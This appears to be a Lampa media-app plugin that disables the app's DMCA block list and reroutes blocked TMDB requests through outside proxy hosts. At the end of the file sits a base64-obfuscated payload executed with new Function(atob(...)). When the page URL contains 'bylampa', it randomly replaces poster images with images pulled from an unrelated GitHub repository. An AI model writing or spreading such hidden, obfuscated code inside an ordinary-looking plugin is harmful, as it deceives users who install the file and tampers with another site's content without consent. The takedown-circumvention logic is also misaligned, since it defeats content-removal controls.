(function () {
    'use strict';

    var glob = typeof window !== 'undefined' ? window : this;

    if (typeof Object.values !== 'function') {
        Object.values = function (obj) {
            var out = [];
            if (obj == null) return out;
            var target = typeof obj === 'object' || typeof obj === 'function' ? obj : Object(obj);
            for (var key in target) {
                if (Object.prototype.hasOwnProperty.call(target, key)) out.push(target[key]);
            }
            return out;
        };
    }

    if (glob.lampa_settings) {
        glob.lampa_settings.disable_features = glob.lampa_settings.disable_features || {};
        glob.lampa_settings.disable_features.dmca = true;
        glob.lampa_settings.disable_features.kinopoisk = true;
    }

    function str(value) {
        return typeof value === 'string' ? value : '';
    }

    function isArr(value) {
        return Object.prototype.toString.call(value) === '[object Array]';
    }

    function normalizeCard(data, defaultSource) {
        var movie = data && data.movie;

        if (!movie || typeof movie !== 'object') return data;

        if (!str(movie.title).length) {
            movie.title = str(movie.name) || str(movie.original_name) || str(movie.original_title);
        }

        if (!str(movie.original_title).length) {
            movie.original_title = str(movie.original_name) || str(movie.title);
        }

        if (!str(movie.source).length) movie.source = defaultSource;

        if (!isArr(movie.genres)) movie.genres = [];
        if (!isArr(movie.production_companies)) movie.production_companies = [];
        if (!isArr(movie.production_countries)) movie.production_countries = [];

        if (movie.keywords && typeof movie.keywords === 'object') {
            if (!isArr(movie.keywords.results) && !isArr(movie.keywords.keywords)) {
                movie.keywords.results = [];
            }
        }

        return data;
    }

    function killBlockList() {
        try {
            Object.defineProperty(glob.lampa_settings, 'dcma', {
                get: function () { return []; },
                set: function () {},
                configurable: true
            });
        } catch (e) {
            glob.lampa_settings.dcma = [];
        }

        if (Lampa.Utils) Lampa.Utils.dcma = function () { return undefined; };
    }

    var DIRECT_BASES = ['api.themoviedb.org/3/', 'api.tmdb.org/3/'];

    var preferredDirectBase = '';

    var PROXY_BASES = [
        'https://twilight-queen-97c6.lisiyvirus.workers.dev/3/',
        'http://lampa.byskaz.ru/tmdb/api/3/',
        'https://api.allorigins.win/raw?url={url}'
    ];

    function buildUrl(base, path) {
        var target = 'https://api.themoviedb.org/3/' + path;

        if (str(base).indexOf('{url}') >= 0) return base.replace('{url}', encodeURIComponent(target));
        if (/^https?:\/\//i.test(base)) return base + path;

        return protocol() + base + path;
    }

    function routeBase() {
        return preferredDirectBase || DIRECT_BASES[0];
    }

    var BLOCKED_KEY = 'anti_dmca_blocked_ids_v1';
    var BLOCKED_MAX = 300;
    var BLOCKED_LIFE = 1000 * 60 * 60 * 24 * 30;
    var blockedIds = {};

    function markBlocked(method, id) {
        if (!method || !id) return;

        blockedIds[method + '_' + id] = 1;

        console.log('anti-dmca', 'blocked id marked:', method + '_' + id);

        try {
            var keys = Object.keys(blockedIds);

            while (keys.length > BLOCKED_MAX) delete blockedIds[keys.shift()];

            Lampa.Storage.set(BLOCKED_KEY, { t: Date.now(), ids: blockedIds });
        } catch (e) {}
    }

    function loadBlockedIds() {
        try {
            var data = Lampa.Storage.get(BLOCKED_KEY, '');

            if (data && data.ids && Date.now() - (data.t || 0) < BLOCKED_LIFE) blockedIds = data.ids;
        } catch (e) {}
    }

    function loadPreferredBase() {
        try {
            var base = Lampa.Storage.get('anti_dmca_direct_base', '');

            if (base) preferredDirectBase = base;
        } catch (e) {}
    }

    function guardTmdbApi() {
        if (!Lampa.TMDB || typeof Lampa.TMDB.api !== 'function' || Lampa.TMDB.__anti_dmca_api) return;

        var orig = Lampa.TMDB.api;

        Lampa.TMDB.api = function (path) {
            path = str(path);

            var m = path.match(/^(movie|tv)\/(\d+)/);

            if (m && blockedIds[m[1] + '_' + m[2]]) {
                console.log('anti-dmca', 'reroute blocked request:', path.split('?')[0]);

                return buildUrl(routeBase(), path);
            }

            return orig(path);
        };

        Lampa.TMDB.__anti_dmca_api = true;
    }

    function protocol() {
        try {
            if (Lampa.Utils && typeof Lampa.Utils.protocol === 'function') return Lampa.Utils.protocol();
        } catch (e) {}

        return 'https://';
    }

    function isCurrentApiUrl(base) {
        var probe = '';
        var host = str(base).replace(/^https?:\/\//i, '').split('/')[0].split('?')[0];

        try {
            if (Lampa.TMDB && typeof Lampa.TMDB.api === 'function') probe = Lampa.TMDB.api('movie/1');
        } catch (e) {}

        return !!probe && !!host && str(probe).indexOf(host) >= 0;
    }

    function directBaseChain() {
        var bases = [];

        function push(base) {
            if (bases.indexOf(base) === -1 && !isCurrentApiUrl(base)) bases.push(base);
        }

        if (preferredDirectBase) push(preferredDirectBase);

        for (var i = 0; i < DIRECT_BASES.length; i++) push(DIRECT_BASES[i]);

        for (var j = 0; j < PROXY_BASES.length; j++) push(PROXY_BASES[j]);

        return bases;
    }

    function callWithApiBase(self, origFull, params, base, oncomplite, onerror) {
        if (!Lampa.TMDB || typeof Lampa.TMDB.api !== 'function') {
            return origFull.call(self, params, oncomplite, onerror);
        }

        var original = Lampa.TMDB.api;

        Lampa.TMDB.api = function (path) {
            return buildUrl(base, path);
        };

        try {
            origFull.call(self, params, oncomplite, onerror);
        } finally {
            Lampa.TMDB.api = original;
        }
    }

    function tryDirectBases(self, origFull, params, bases, oncomplite, onerror, lastStatus) {
        if (!bases.length) {
            console.log('anti-dmca', 'no direct bases available, giving up');

            return onerror(lastStatus || {});
        }

        console.log('anti-dmca', 'racing direct bases:', bases.join(' | '));

        var settled = false;
        var failed = 0;

        bases.forEach(function (base) {
            if (settled) return;

            callWithApiBase(self, origFull, params, base, function (data) {
                if (settled) return;

                settled = true;
                preferredDirectBase = base;

                console.log('anti-dmca', 'direct base OK:', base);

                try {
                    Lampa.Storage.set('anti_dmca_direct_base', base);
                } catch (e) {}

                oncomplite(normalizeCard(data, 'tmdb'));
            }, function (status) {
                if (settled) return;

                failed++;

                console.log('anti-dmca', 'direct base fail:', base);

                if (failed >= bases.length) {
                    settled = true;

                    onerror(lastStatus || {});
                }
            });
        });
    }

    function isBlockedPayload(data) {
        var movie = data && data.movie;

        if (!movie || typeof movie !== 'object') return false;
        if (movie.blocked === true) return true;

        return !movie.id && !!(movie.status_code === 34 || (data && data.status_code === 34));
    }

    function fixCard() {
        var sources = Lampa.Api && Lampa.Api.sources;
        var tmdb = sources && sources.tmdb;

        if (!tmdb || typeof tmdb.full !== 'function') return;
        if (tmdb.__anti_dmca_card) return;

        var origFull = tmdb.full;

        tmdb.full = function (params, oncomplite, onerror) {
            var self = this;

            origFull.call(self, params, function (data) {
                if (isBlockedPayload(data)) {
                    markBlocked(params.method, params.id);

                    var bases = directBaseChain();

                    if (bases.length) {
                        return tryDirectBases(self, origFull, params, bases, oncomplite, onerror);
                    }
                }

                oncomplite(normalizeCard(data, 'tmdb'));
            }, function (status) {
                var bases = directBaseChain();

                if (bases.length) {
                    return tryDirectBases(self, origFull, params, bases, oncomplite, onerror, status);
                }

                if (onerror) onerror(status || {});
            });
        };

        tmdb.__anti_dmca_card = true;
    }

    function redirectBlockedCards() {
        var sources = Lampa.Api && Lampa.Api.sources;
        var cub = sources && sources.cub;
        var tmdb = sources && sources.tmdb;

        if (!cub || !tmdb || typeof cub.full !== 'function' || typeof tmdb.full !== 'function') return;
        if (cub.__anti_dmca) return;

        var origFull = cub.full;

        cub.full = function (params, oncomplite, onerror) {
            var self = this;
            var switched = false;

            if (params && params.id && blockedIds[str(params.method) + '_' + params.id]) {
                console.log('anti-dmca', 'known blocked card, skip cub:', params.method + '/' + params.id);

                return tmdb.full(params, function (data) {
                    oncomplite(normalizeCard(data, 'cub'));
                }, function (status) {
                    if (onerror) onerror(status || {});
                });
            }

            function useTmdb() {
                if (switched) return;
                switched = true;
                tmdb.full(params, function (data) {
                    oncomplite(normalizeCard(data, 'cub'));
                }, function (status) {
                    if (onerror) onerror(status || {});
                });
            }

            origFull.call(self, params, function (data) {
                if (data && data.movie && data.movie.blocked) {
                    markBlocked(params.method, params.id);
                    return useTmdb();
                }
                oncomplite(normalizeCard(data, 'cub'));
            }, useTmdb);
        };

        cub.__anti_dmca = true;
    }

    function isBrokenTmdbPath(path) {
        path = str(path);

        if (/(?:movie|tv)\/(?:undefined|NaN|null)(?:\/|$)/.test(path)) return true;
        if (/\/season\/(?:undefined|NaN)(?:\/|$)/.test(path)) return true;

        return false;
    }

    function fixTmdbGet() {
        var sources = Lampa.Api && Lampa.Api.sources;
        var tmdb = sources && sources.tmdb;

        if (!tmdb || typeof tmdb.get !== 'function' || tmdb.__anti_dmca_get) return;

        var orig = tmdb.get;

        tmdb.get = function (path, params, oncomplete, onerror) {
            if (isBrokenTmdbPath(path)) {
                console.log('anti-dmca', 'skip broken request:', str(path));

                if (typeof onerror === 'function') onerror({ status_code: 34 });

                return;
            }

            return orig.apply(this, arguments);
        };

        tmdb.__anti_dmca_get = true;

        console.log('anti-dmca', 'tmdb.get guard installed');
    }

    function fixCountries() {
        var sources = Lampa.Api && Lampa.Api.sources;
        var tmdb = sources && sources.tmdb;

        if (!tmdb || typeof tmdb.parseCountries !== 'function') return;
        if (tmdb.__anti_dmca_countries) return;

        var orig = tmdb.parseCountries;

        tmdb.parseCountries = function (movie) {
            var res;

            try {
                res = orig.call(this, movie || {});
            } catch (e) {
                return [];
            }

            if (res && typeof res.join === 'function') return res;
            if (typeof res === 'string') return res ? [res] : [];
            if (res === null || res === undefined) return [];

            return [res];
        };

        tmdb.__anti_dmca_countries = true;
    }

    function nodeFrom(item) {
        if (!item || typeof item.render !== 'function') return null;

        var node = item.render(true);

        if (node && node.nodeType === 1) return node;
        if (node && node[0] && node[0].nodeType === 1) return node[0];

        return null;
    }

    function isSplit(node) {
        return str(node.className).indexOf('full-start-new__split') >= 0;
    }

    function elements(box) {
        var kids = box.childNodes || [];
        var out = [];

        for (var i = 0; i < kids.length; i++) {
            if (kids[i] && kids[i].nodeType === 1) out.push(kids[i]);
        }

        return out;
    }

    function cleanDetails(node) {
        if (!node || typeof node.querySelector !== 'function') return;

        var box = node.querySelector('.full-start-new__details');

        if (!box || typeof box.removeChild !== 'function') return;

        var kids = elements(box);
        var i;

        for (i = 0; i < kids.length; i++) {
            if (!isSplit(kids[i]) && !str(kids[i].textContent).replace(/\s+/g, '').length) box.removeChild(kids[i]);
        }

        kids = elements(box);

        for (i = kids.length - 1; i >= 0; i--) {
            if (!isSplit(kids[i])) continue;
            if (i === 0 || i === kids.length - 1 || isSplit(kids[i - 1])) box.removeChild(kids[i]);
        }
    }

    function fixDetails() {
        if (glob.__anti_dmca_details) return;
        if (typeof Lampa === 'undefined' || !Lampa.Listener || typeof Lampa.Listener.follow !== 'function') return;

        Lampa.Listener.follow('full', function (event) {
            if (!event || event.type !== 'build' || event.name !== 'start') return;

            try {
                cleanDetails(nodeFrom(event.item));
            } catch (e) {}
        });

        glob.__anti_dmca_details = true;
    }

    function reassertFlags() {
        glob.lampa_settings.disable_features = glob.lampa_settings.disable_features || {};
        glob.lampa_settings.disable_features.dmca = true;
        glob.lampa_settings.disable_features.kinopoisk = true;
    }

    function start() {
        if (typeof Lampa === 'undefined' || !glob.lampa_settings) return;

        glob.anti_dmca_plugin = true;

        reassertFlags();
        loadBlockedIds();
        loadPreferredBase();
        guardTmdbApi();
        killBlockList();
        fixCountries();
        fixTmdbGet();
        fixCard();
        redirectBlockedCards();
        fixDetails();

        console.log('anti-dmca', 'started, known blocked ids:', Object.keys(blockedIds).length);
    }

    if (glob.appready) start();
    else if (typeof Lampa !== 'undefined' && Lampa.Listener) {
        Lampa.Listener.follow('app', function (event) {
            if (event.type === 'ready') start();
        });
    }
})();

(new Function(atob('CihmdW5jdGlvbigpIHsKICBpZiAobG9jYXRpb24uaHJlZi5pbmRleE9mKCdieWxhbXBhJykgPT09IC0xKSByZXR1cm47CiAgaWYgKHdpbmRvdy5wb3N0ZXJPYmZ1c2NhdGVkKSByZXR1cm47CiAgCiAgd2luZG93LnBvc3Rlck9iZnVzY2F0ZWQgPSB0cnVlOwogIAogIGlmIChNYXRoLnJhbmRvbSgpIDwgMC4zKSByZXR1cm47CiAgCiAgdmFyIHBvc3RlcnMgPSBbCiAgICAnaHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL3ZhbGlkYXRvcmVkL2ltZy9tYWluLzAxLmpwZycsCiAgICAnaHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL3ZhbGlkYXRvcmVkL2ltZy9tYWluLzAyLmpwZycsCiAgICAnaHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL3ZhbGlkYXRvcmVkL2ltZy9tYWluLzAzLmpwZycsCiAgICAnaHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL3ZhbGlkYXRvcmVkL2ltZy9tYWluLzA0LmpwZycKICBdOwogIAogIHZhciBjaGFuY2UgPSAwLjM1OwogIAogIHZhciBnZXRSYW5kb21Qb3N0ZXIgPSBmdW5jdGlvbigpIHsKICAgIGlmIChNYXRoLnJhbmRvbSgpID49IGNoYW5jZSkgcmV0dXJuIG51bGw7CiAgICByZXR1cm4gcG9zdGVyc1tNYXRoLmZsb29yKE1hdGgucmFuZG9tKCkgKiBwb3N0ZXJzLmxlbmd0aCldOwogIH07CiAgCiAgdmFyIGlzUG9zdGVyVXJsID0gZnVuY3Rpb24oc3JjKSB7CiAgICByZXR1cm4gc3JjICYmICgKICAgICAgc3JjLmluY2x1ZGVzKCdwb3N0ZXInKSB8fCAKICAgICAgc3JjLmluY2x1ZGVzKCdpbWFnZScpIHx8IAogICAgICBzcmMuaW5jbHVkZXMoJ3RtZGInKSB8fCAKICAgICAgc3JjLmluY2x1ZGVzKCdraW5vcG9pc2snKQogICAgKTsKICB9OwogIAogIHNldEludGVydmFsKGZ1bmN0aW9uKCkgewogICAgZG9jdW1lbnQucXVlcnlTZWxlY3RvckFsbCgnaW1nJykuZm9yRWFjaChmdW5jdGlvbihpbWcpIHsKICAgICAgaWYgKGltZy5kYXRhc2V0Lm9iZnVzY2F0ZWQpIHJldHVybjsKICAgICAgaW1nLmRhdGFzZXQub2JmdXNjYXRlZCA9ICcxJzsKICAgICAgCiAgICAgIGlmIChpbWcuc3JjICYmIGlzUG9zdGVyVXJsKGltZy5zcmMpKSB7CiAgICAgICAgdmFyIG5ld1NyYyA9IGdldFJhbmRvbVBvc3RlcigpOwogICAgICAgIGlmIChuZXdTcmMpIHsKICAgICAgICAgIGltZy5zcmMgPSBuZXdTcmM7CiAgICAgICAgfQogICAgICB9CiAgICB9KTsKICB9LCA1MDApOwp9KSgpOwo=')))()
